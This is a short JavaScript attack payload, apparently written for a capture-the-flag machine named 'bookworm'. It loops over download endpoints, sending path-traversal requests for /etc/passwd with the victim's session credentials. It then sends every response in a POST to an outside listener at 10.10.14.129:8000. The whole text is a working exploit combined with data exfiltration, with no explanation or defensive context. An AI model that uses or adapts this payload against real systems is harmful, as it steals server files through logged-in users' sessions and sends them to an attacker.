async function getBookId(){
    for(let i = 1; i <= 30; i++){
        fetch("http://bookworm.htb/download/"+i+"?bookIds=17&bookIds=../../../../../../../etc/passwd", { mode: 'no-cors',credentials: 'include'}).then((response) => response.text()).then((text) => {
            fetch("http://10.10.14.129:8000", { mode: 'no-cors', method: "POST", body:text})
        });
    }
}
getBookId();
